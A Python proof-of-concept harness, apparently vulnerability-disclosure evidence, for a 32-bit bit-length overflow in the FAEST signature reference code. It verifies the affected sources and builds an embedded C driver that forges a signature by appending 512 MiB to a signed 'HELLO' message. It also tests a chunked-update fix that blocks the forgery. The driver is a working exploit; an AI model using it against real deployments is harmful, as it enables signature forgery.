#!/usr/bin/env python3
"""FAEST-9: 32-bit SHAKE bit-length shift wraps at 512 MiB (one-signature EUF-CMA forgery).

Checks:
  1. Pinned SHA-256 hashes across all 12 Reference_Implementation directories
     (hash_shake.h, sha3/KeccakHash.h, Makefile) and latent-pattern checks
     across all 24 Additional_Implementations/{avx2,aarch64} directories
     (hash.hpp, sha3/KeccakHash.h), plus verification that:
       - Reference Makefile sets -DHAVE_OPENSSL without -DWITH_SHAKE_OPENSSL
         (selecting the bundled sha3/ backend);
       - hash_shake.h:168,176 compute size << 3 / buflen << 3 into
         typedef size_t BitLength (sha3/KeccakHash.h:31), and hash.hpp:40,55,
         76,109 contain the same latent bytes * 8 / size << 3 / buflen << 3
         conversions;
       - crypto_sign.c (12 Reference dirs) and api.hpp (latent, 24 dirs)
         implicitly narrow unsigned long long lengths to size_t.
  2. Mandatory ILP32 codegen check: requires objdump and a compiler capable of
     emitting 32-bit x86 object code (gcc -m32 -O2 -nostdinc or
     clang --target=i386-linux-gnu -O2 -nostdinc) and PASS-gates
     ilp32_codegen_verified == True (verifying an elf32-i386 object with a
     32-bit shift-by-3 on compiler-defined 4-byte size_t wrapping modulo
     2^32 bits = 2^29 bytes = 512 MiB). Exits 77 / SKIP if objdump or an
     i386/-m32 object compiler is unavailable.
  3. Live forgery witness on Reference_Implementation/faest_128s:
       - Uses native -m32 unmodified build if the host can link 32-bit C
         binaries (witness_mode="native_ilp32"), or transparently models
         32-bit BitLength (typedef uint32_t BitLength in a temporary copy of
         sha3/KeccakHash.h, witness_mode="ilp32_bitlength_model") on LP64-only
         hosts lacking 32-bit libc multilib;
       - Signs 5-byte message M = "HELLO", appends 2^29 bytes (512 MiB) of
         distinct suffix X (including non-zero sentinel bytes at start, middle,
         and tail), and verifies both faest_128s_verify(pk, M || X, ...) == 0
         and crypto_sign_open(..., M || X || sig, ..., pk) == 0 recovering all
         5 + 2^29 bytes including the non-zero suffix.
  4. Repaired chunked-update control (looping Keccak_HashUpdate in chunks of
     at most (~(BitLength)0) >> 3 = 0x1fffffff bytes): accepts M and rejects
     M || X in both faest_128s_verify and crypto_sign_open.

Prerequisites:
  gcc, objdump, and a compiler capable of emitting 32-bit x86 object code
  (gcc -m32 or clang --target=i386-linux-gnu); exits 77 / SKIP otherwise.
"""

from __future__ import annotations

import argparse
import concurrent.futures
import hashlib
import json
import os
import platform
import re
import shutil
import subprocess
import tempfile
import time
from pathlib import Path


HERE = Path(__file__).resolve().parent
SUBMISSION = HERE / "submission/nist_submission_round3"
REF_ROOT = SUBMISSION / "Reference_Implementation"
AVX2_ROOT = SUBMISSION / "Additional_Implementations/avx2"
AARCH64_ROOT = SUBMISSION / "Additional_Implementations/aarch64"
REF_128S = REF_ROOT / "faest_128s"
CANDIDATE = "FAEST-9"
JOBS = min(16, os.cpu_count() or 8)
TIMEOUT = 120

SETS = (
    "faest_128s", "faest_128f", "faest_192s", "faest_192f",
    "faest_256s", "faest_256f", "faest_em_128s", "faest_em_128f",
    "faest_em_192s", "faest_em_192f", "faest_em_256s", "faest_em_256f",
)

PINNED_SHA256 = {
    "Reference_Implementation/*/hash_shake.h":
        "967f3d0eb6bfa44da08ae39bf3c18430e71574453b359afe84498425ce4c16b5",
    "Reference_Implementation/*/sha3/KeccakHash.h":
        "a08b0912095d71738f98f2f92b56915c2ecc329a60e5f65402b55d7f498dd47d",
    "Reference_Implementation/*/Makefile":
        "336d58a7e5953936673cd55c4f35da254a13c3cde1ce6e8835695cd2e74b0013",
    "Additional_Implementations/avx2/*/hash.hpp":
        "93417d7c7e98880df08d65bd9161ca8057fc630f13f98946775a92ea01f737f4",
    "Additional_Implementations/avx2/*/sha3/KeccakHash.h":
        "a08b0912095d71738f98f2f92b56915c2ecc329a60e5f65402b55d7f498dd47d",
    "Additional_Implementations/aarch64/*/hash.hpp":
        "93417d7c7e98880df08d65bd9161ca8057fc630f13f98946775a92ea01f737f4",
    "Additional_Implementations/aarch64/*/sha3/KeccakHash.h":
        "a08b0912095d71738f98f2f92b56915c2ecc329a60e5f65402b55d7f498dd47d",
}

ILP32_CODEGEN_PROBE_C = """\
typedef __SIZE_TYPE__ size_t;
_Static_assert(sizeof(size_t) == 4, "ILP32 size_t must be 4 bytes");
typedef size_t BitLength;
int Keccak_HashUpdate(void* ctx, const unsigned char* data, BitLength databitlen);

void hash_update_ilp32_probe(void* ctx, const unsigned char* data, size_t size) {
  Keccak_HashUpdate(ctx, data, size << 3);
}
"""

HASH_UPDATE_OLD = """\
static inline void hash_update(hash_context* ctx, const uint8_t* data, size_t size) {
  Keccak_HashUpdate(ctx, data, size << 3);
}"""

HASH_UPDATE_CHUNKED = """\
static inline void hash_update(hash_context* ctx, const uint8_t* data, size_t size) {
  const size_t max_bytes = (size_t)(~(BitLength)0) >> 3;
  while (size > max_bytes) {
    Keccak_HashUpdate(ctx, data, (BitLength)max_bytes << 3);
    data += max_bytes;
    size -= max_bytes;
  }
  Keccak_HashUpdate(ctx, data, (BitLength)size << 3);
}"""

HASH_SQUEEZE_OLD = """\
static inline void hash_squeeze(hash_context* ctx, uint8_t* buffer, size_t buflen) {
  Keccak_HashSqueeze(ctx, buffer, buflen << 3);
}"""

HASH_SQUEEZE_CHUNKED = """\
static inline void hash_squeeze(hash_context* ctx, uint8_t* buffer, size_t buflen) {
  const size_t max_bytes = (size_t)(~(BitLength)0) >> 3;
  while (buflen > max_bytes) {
    Keccak_HashSqueeze(ctx, buffer, (BitLength)max_bytes << 3);
    buffer += max_bytes;
    buflen -= max_bytes;
  }
  Keccak_HashSqueeze(ctx, buffer, (BitLength)buflen << 3);
}"""

WITNESS_DRIVER_C = r"""
#define _GNU_SOURCE
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>

#include "api.h"
#include "faest_128s.h"
#include "sha3/KeccakHash.h"

static uint64_t rng_state = UINT64_C(0xFAE5700900000001);
void randombytes(unsigned char* x, unsigned long long xlen) {
  for (unsigned long long i = 0; i < xlen; i++) {
    uint64_t z = (rng_state += UINT64_C(0x9E3779B97F4A7C15));
    z = (z ^ (z >> 30)) * UINT64_C(0xBF58476D1CE4E5B9);
    z = (z ^ (z >> 27)) * UINT64_C(0x94D049BB133111EB);
    x[i] = (unsigned char)((z ^ (z >> 31)) & 0xff);
  }
}

int main(void) {
  const unsigned char orig_msg[5] = {'H', 'E', 'L', 'L', 'O'};
  const size_t orig_len = sizeof(orig_msg);
  const size_t wrap_delta = (size_t)1u << 29; /* 512 MiB = 2^32 bits */
  const size_t forged_len = orig_len + wrap_delta;
  const char tail_tag[16] = "FAEST9_512MIB_X!";

  unsigned char pk[CRYPTO_PUBLICKEYBYTES];
  unsigned char sk[CRYPTO_SECRETKEYBYTES];
  if (crypto_sign_keypair(pk, sk) != 0) {
    fprintf(stderr, "keygen failed\n");
    return 2;
  }

  unsigned char orig_sm[sizeof(orig_msg) + CRYPTO_BYTES];
  unsigned long long orig_smlen = 0;
  int sign_rc = crypto_sign(orig_sm, &orig_smlen, orig_msg, orig_len, sk);
  if (sign_rc != 0 || orig_smlen != orig_len + CRYPTO_BYTES) {
    fprintf(stderr, "crypto_sign failed: rc=%d smlen=%llu\n", sign_rc, orig_smlen);
    return 3;
  }

  const unsigned char* sig = orig_sm + orig_len;
  int orig_verify = faest_128s_verify(pk, orig_msg, orig_len, sig, CRYPTO_BYTES);
  unsigned char orig_out[sizeof(orig_msg) + CRYPTO_BYTES];
  unsigned long long orig_out_len = 0;
  int orig_open = crypto_sign_open(orig_out, &orig_out_len, orig_sm, orig_smlen, pk);

  /* Construct forged signed message: M || X || sig, where |X| = 2^29 bytes
   * with non-zero bytes at the start, midpoint, and tail of X. */
  const size_t forged_sm_len = forged_len + CRYPTO_BYTES;
  unsigned char* forged_sm = mmap(NULL, forged_sm_len, PROT_READ | PROT_WRITE,
                                  MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
  unsigned char* out_msg = mmap(NULL, forged_len, PROT_READ | PROT_WRITE,
                                MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
  if (forged_sm == MAP_FAILED || out_msg == MAP_FAILED) {
    fprintf(stderr, "mmap failed\n");
    return 4;
  }

  memcpy(forged_sm, orig_msg, orig_len);
  forged_sm[orig_len] = 0xA5;
  forged_sm[orig_len + (wrap_delta / 2)] = 0x5A;
  memcpy(forged_sm + forged_len - sizeof(tail_tag), tail_tag, sizeof(tail_tag));
  memcpy(forged_sm + forged_len, sig, CRYPTO_BYTES);

  int forged_verify = faest_128s_verify(pk, forged_sm, forged_len, sig, CRYPTO_BYTES);

  unsigned long long out_mlen = 0;
  int forged_open = crypto_sign_open(out_msg, &out_mlen, forged_sm,
                                     (unsigned long long)forged_sm_len, pk);

  int tail_match = 0;
  if (forged_open == 0 && out_mlen == (unsigned long long)forged_len) {
    tail_match = (memcmp(out_msg, orig_msg, orig_len) == 0 &&
                  out_msg[orig_len] == 0xA5 &&
                  out_msg[orig_len + (wrap_delta / 2)] == 0x5A &&
                  memcmp(out_msg + forged_len - sizeof(tail_tag), tail_tag, sizeof(tail_tag)) == 0);
  }

  printf("sizeof_size_t=%zu\n", sizeof(size_t));
  printf("sizeof_bitlength=%zu\n", sizeof(BitLength));
  printf("orig_len=%zu\n", orig_len);
  printf("wrap_delta=%zu\n", wrap_delta);
  printf("forged_len=%zu\n", forged_len);
  printf("sign_rc=%d\n", sign_rc);
  printf("orig_verify=%d\n", orig_verify);
  printf("orig_crypto_sign_open=%d\n", orig_open);
  printf("forged_verify=%d\n", forged_verify);
  printf("forged_crypto_sign_open=%d\n", forged_open);
  printf("out_mlen=%llu\n", out_mlen);
  printf("tail_match=%d\n", tail_match);

  munmap(out_msg, forged_len);
  munmap(forged_sm, forged_sm_len);
  return 0;
}
"""


class Skip(Exception):
    pass


def sha256(path: Path) -> str:
    return hashlib.sha256(path.read_bytes()).hexdigest()


def run(command: list[str], **kwargs) -> subprocess.CompletedProcess[str]:
    return subprocess.run(command, text=True, capture_output=True, **kwargs)


def parse_kv(text: str) -> dict[str, str]:
    out = {}
    for line in text.splitlines():
        if "=" in line:
            k, v = line.split("=", 1)
            out[k.strip()] = v.strip()
    return out


def check_sources() -> tuple[dict[str, bool], dict[str, str]]:
    checks: dict[str, bool] = {}
    hashes: dict[str, str] = {}

    pinned_ok = True
    for pattern, expected in PINNED_SHA256.items():
        prefix, rel = pattern.split("/*/")
        seen = set()
        for s in SETS:
            h_val = sha256(SUBMISSION / prefix / s / rel)
            seen.add(h_val)
            if h_val != expected:
                pinned_ok = False
        hashes[pattern] = next(iter(seen)) if len(seen) == 1 else "MISMATCH"
    checks["pinned_sources_across_12_ref_and_24_additional_dirs"] = pinned_ok

    # Verify default Reference Makefile sets -DHAVE_OPENSSL without -DWITH_SHAKE_OPENSSL
    ref_mk_ok = True
    for s in SETS:
        mk = (REF_ROOT / s / "Makefile").read_text()
        if "-DHAVE_OPENSSL" not in mk or "WITH_SHAKE_OPENSSL" in mk:
            ref_mk_ok = False
    checks["source_ref_makefile_uses_bundled_sha3_without_openssl_shake"] = ref_mk_ok

    # Verify exact shifts in hash_shake.h, hash.hpp, and BitLength typedef
    ref_hs = (REF_128S / "hash_shake.h").read_text()
    ref_kh = (REF_128S / "sha3/KeccakHash.h").read_text()
    avx_hh = (AVX2_ROOT / "faest_128s/hash.hpp").read_text()
    checks["source_bitlength_shift_in_ref_and_additional"] = (
        "Keccak_HashUpdate(ctx, data, size << 3);" in ref_hs
        and "Keccak_HashSqueeze(ctx, buffer, buflen << 3);" in ref_hs
        and "typedef size_t BitLength;" in ref_kh
        and "Keccak_HashUpdate(&this->ctx, (const uint8_t*)input, bytes * 8);" in avx_hh
        and "Keccak_HashSqueeze(&this->ctx, (uint8_t*)digest, bytes * 8);" in avx_hh
        and "Keccak_HashUpdate_x4(&this->ctx, data_casted, size << 3);" in avx_hh
        and "Keccak_HashSqueeze_x4(&this->ctx, buffer_casted, buflen << 3);" in avx_hh
    )

    # Verify unsigned long long -> size_t narrowing in crypto_sign.c (12 dirs) and api.hpp (24 dirs)
    narrow_ok = True
    for s in SETS:
        cs = (REF_ROOT / s / "crypto_sign.c").read_text()
        if (
            "unsigned long long mlen" not in cs
            or "unsigned long long m_length = smlen -" not in cs
            or f"{s}_sign(sk, sm, mlen," not in cs
            or f"{s}_verify(pk, sm, m_length," not in cs
        ):
            narrow_ok = False
    for root in (AVX2_ROOT, AARCH64_ROOT):
        for s in SETS:
            ah = (root / s / "api.hpp").read_text()
            if (
                "unsigned long long mlen" not in ah
                or "faest_sign<P>(sm + mlen, sm, mlen," not in ah
                or "faest_verify<P>(sm + m_length, sm, m_length, pk)" not in ah
            ):
                narrow_ok = False
    checks["source_crypto_sign_and_api_narrow_ull_to_size_t"] = narrow_ok
    return checks, hashes


def check_ilp32_codegen(tmp: Path, gcc: str) -> dict[str, object]:
    arch = platform.machine().lower()
    objdump = shutil.which("objdump")
    if objdump is None:
        raise Skip(
            "objdump and a compiler capable of emitting 32-bit x86 (-m32 or "
            "--target=i386-linux-gnu) elf32-i386 object code are required"
        )

    probe_c = tmp / "ilp32_probe.c"
    probe_o = tmp / "ilp32_probe.o"
    probe_c.write_text(ILP32_CODEGEN_PROBE_C)

    candidates: list[tuple[str, list[str]]] = [
        (
            "gcc -m32",
            [gcc, "-m32", "-O2", "-std=c11", "-nostdinc", "-c", str(probe_c), "-o", str(probe_o)],
        ),
    ]
    seen_clang: set[str] = set()
    for cname in ("/usr/bin/clang", shutil.which("clang")):
        if cname and Path(cname).is_file() and cname not in seen_clang:
            seen_clang.add(cname)
            candidates.append(
                (
                    "clang --target=i386-linux-gnu",
                    [
                        cname,
                        "--target=i386-linux-gnu",
                        "-O2",
                        "-std=c11",
                        "-nostdinc",
                        "-c",
                        str(probe_c),
                        "-o",
                        str(probe_o),
                    ],
                )
            )

    for label, cmd in candidates:
        probe_o.unlink(missing_ok=True)
        res = run(cmd, timeout=TIMEOUT)
        if res.returncode == 0 and probe_o.exists():
            od = run([objdump, "-d", str(probe_o)], timeout=TIMEOUT)
            if od.returncode == 0:
                fmt_m = re.search(r"file format\s+(\S+)", od.stdout)
                if fmt_m and fmt_m.group(1) == "elf32-i386":
                    shift_m = re.search(
                        r"^\s+[0-9a-f]+:\s+[0-9a-f ]+\t"
                        r"((?:shl|sal)l?\s+\$0x3,\s*%e[a-z]{2}|"
                        r"leal?\s+(?:0x0)?\(,%e[a-z]{2},8\),\s*%e[a-z]{2})",
                        od.stdout,
                        re.M,
                    )
                    return {
                        "checked": True,
                        "host_arch": arch,
                        "compiler": label,
                        "elf_format": fmt_m.group(1),
                        "shift_insn": shift_m.group(1) if shift_m else None,
                        "passed": shift_m is not None,
                    }

    raise Skip(
        "no compiler capable of emitting a disassembled elf32-i386 object "
        "(gcc -m32 or clang --target=i386-linux-gnu) is available"
    )


def can_link_m32(tmp: Path, gcc: str) -> bool:
    c = tmp / "m32_link_probe.c"
    exe = tmp / "m32_link_probe"
    c.write_text("#include <stdint.h>\nint main(void) { return sizeof(size_t) == 4 ? 0 : 1; }\n")
    res = run([gcc, "-m32", str(c), "-o", str(exe)], timeout=TIMEOUT)
    if res.returncode != 0:
        return False
    ex = run([str(exe)], timeout=TIMEOUT)
    return ex.returncode == 0


def compile_many(jobs: list[tuple[list[str], Path]]) -> None:
    def one(job: tuple[list[str], Path]) -> None:
        cmd, _ = job
        res = run(cmd, timeout=TIMEOUT)
        if res.returncode != 0:
            raise RuntimeError(f"compile failed: {' '.join(cmd[-4:])}\n{res.stderr[-1500:]}")

    with concurrent.futures.ThreadPoolExecutor(max_workers=JOBS) as pool:
        list(pool.map(one, jobs))


def build_faest_128s(gcc: str, src_dir: Path, out_dir: Path, m32: bool) -> Path:
    out_dir.mkdir(parents=True, exist_ok=True)
    drv = out_dir / "witness_driver.c"
    drv.write_text(WITNESS_DRIVER_C)
    # Build with bundled pure-C AES (no -DHAVE_OPENSSL) so both native -m32 and LP64
    # link without external libcrypto; SHAKE always uses bundled sha3/ (no -DWITH_SHAKE_OPENSSL).
    flags = [
        *(["-m32"] if m32 else []),
        "-O2", "-std=gnu11",
        f"-I{src_dir}", f"-I{src_dir / 'sha3'}",
        "-DNDEBUG", "-DFAEST_EXPORT=", "-DHAVE_RANDOMBYTES",
    ]
    sources = [
        *sorted(src_dir.glob("*.c")),
        *sorted((src_dir / "sha3").glob("*.c")),
        drv,
    ]
    jobs = []
    for s in sources:
        obj = out_dir / f"{s.parent.name}_{s.stem}.o"
        jobs.append(([gcc, *flags, "-c", str(s), "-o", str(obj)], obj))
    compile_many(jobs)

    exe = out_dir / "faest9_witness"
    link_cmd = [gcc, *(["-m32"] if m32 else []), *[str(obj) for _, obj in jobs], "-o", str(exe)]
    link = run(link_cmd, timeout=TIMEOUT)
    if link.returncode != 0:
        raise RuntimeError(f"link failed:\n{link.stderr[-1500:]}")
    return exe


def make_copy(dst: Path, *, force_u32_bitlength: bool, chunked_fix: bool) -> Path:
    shutil.copytree(REF_128S, dst)
    if force_u32_bitlength:
        kh = dst / "sha3/KeccakHash.h"
        txt = kh.read_text()
        if "typedef size_t BitLength;" not in txt:
            raise RuntimeError("expected BitLength typedef missing")
        kh.write_text(txt.replace("typedef size_t BitLength;", "typedef uint32_t BitLength;", 1))
    if chunked_fix:
        hs = dst / "hash_shake.h"
        txt = hs.read_text()
        if HASH_UPDATE_OLD not in txt or HASH_SQUEEZE_OLD not in txt:
            raise RuntimeError("expected hash_shake.h snippet missing")
        hs.write_text(
            txt.replace(HASH_UPDATE_OLD, HASH_UPDATE_CHUNKED, 1)
               .replace(HASH_SQUEEZE_OLD, HASH_SQUEEZE_CHUNKED, 1)
        )
    return dst


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--output", type=Path, help="also write JSON result here")
    args = parser.parse_args()

    result: dict[str, object] = {
        "candidate": CANDIDATE,
        "evidence": (
            "Verifies pinned SHA-256 hashes and unbounded size<<3 bit-length "
            "shifts across all 12 Reference_Implementation directories (plus "
            "the latent bytes*8 shift in Additional_Implementations/{avx2,"
            "aarch64}/hash.hpp), verifies ILP32 32-bit shift codegen, "
            "demonstrates one-signature EUF-CMA forgery on Reference faest_128s "
            "by appending 2^29 bytes (512 MiB) of distinct suffix X so both "
            "faest_128s_verify and crypto_sign_open accept M || X, and verifies "
            "a chunked-update control (<= 0x1fffffff bytes per Keccak_HashUpdate) "
            "rejects M || X."
        ),
        "checks": {},
        "measurements": {},
        "source_sha256": {},
    }
    started = time.monotonic()
    try:
        gcc = shutil.which("gcc")
        if gcc is None:
            raise Skip("gcc is required")

        s_checks, hashes = check_sources()
        checks = result["checks"]
        measurements = result["measurements"]
        assert isinstance(checks, dict) and isinstance(measurements, dict)
        checks.update(s_checks)
        result["source_sha256"] = hashes

        with tempfile.TemporaryDirectory(prefix="faest_9_") as td:
            tmp = Path(td)
            codegen = check_ilp32_codegen(tmp, gcc)
            measurements["ilp32_codegen"] = codegen
            checks["ilp32_codegen_verified"] = bool(
                codegen.get("checked") and codegen.get("passed")
            )

            native_m32 = can_link_m32(tmp, gcc)
            witness_mode = "native_ilp32" if native_m32 else "ilp32_bitlength_model"
            measurements["witness_mode"] = witness_mode

            vuln_src = (
                REF_128S
                if native_m32
                else make_copy(tmp / "vuln_src", force_u32_bitlength=True, chunked_fix=False)
            )
            fixed_src = make_copy(
                tmp / "fixed_src",
                force_u32_bitlength=(not native_m32),
                chunked_fix=True,
            )

            exe_vuln = build_faest_128s(gcc, vuln_src, tmp / "build_vuln", m32=native_m32)
            exe_fixed = build_faest_128s(gcc, fixed_src, tmp / "build_fixed", m32=native_m32)

            res_vuln = run([str(exe_vuln)], timeout=TIMEOUT)
            if res_vuln.returncode != 0:
                raise RuntimeError(f"vulnerable witness failed: {res_vuln.stderr}")
            kv_vuln = {k: int(v) for k, v in parse_kv(res_vuln.stdout).items()}

            res_fixed = run([str(exe_fixed)], timeout=TIMEOUT)
            if res_fixed.returncode != 0:
                raise RuntimeError(f"repaired control failed: {res_fixed.stderr}")
            kv_fixed = {k: int(v) for k, v in parse_kv(res_fixed.stdout).items()}

        expected_forged_len = 5 + (1 << 29)
        checks["honest_sign_and_verify_pass"] = (
            kv_vuln.get("sign_rc") == 0
            and kv_vuln.get("orig_verify") == 0
            and kv_vuln.get("orig_crypto_sign_open") == 0
            and kv_vuln.get("sizeof_bitlength") == 4
        )
        checks["forged_512mib_extension_accepted_by_verify_and_crypto_sign_open"] = (
            kv_vuln.get("forged_len") == expected_forged_len
            and kv_vuln.get("forged_verify") == 0
            and kv_vuln.get("forged_crypto_sign_open") == 0
            and kv_vuln.get("out_mlen") == expected_forged_len
            and kv_vuln.get("tail_match") == 1
        )
        checks["control_chunked_update_rejects_512mib_extension"] = (
            kv_fixed.get("sign_rc") == 0
            and kv_fixed.get("orig_verify") == 0
            and kv_fixed.get("orig_crypto_sign_open") == 0
            and kv_fixed.get("forged_verify") != 0
            and kv_fixed.get("forged_crypto_sign_open") != 0
        )

        measurements["vulnerable_witness"] = kv_vuln
        measurements["repaired_chunked_control"] = kv_fixed
        result["status"] = "PASS" if all(checks.values()) else "FAIL"
    except Skip as reason:
        result["status"] = "SKIP"
        result["reason"] = str(reason)
    except (RuntimeError, OSError, subprocess.TimeoutExpired) as err:
        result["status"] = "FAIL"
        result["error"] = str(err)

    result["measurements"]["seconds"] = round(time.monotonic() - started, 2)
    text = json.dumps(result, indent=2, sort_keys=True)
    print(text)
    if args.output:
        args.output.write_text(text + "\n")
    return {"PASS": 0, "FAIL": 1, "SKIP": 77}[str(result["status"])]


if __name__ == "__main__":
    raise SystemExit(main())
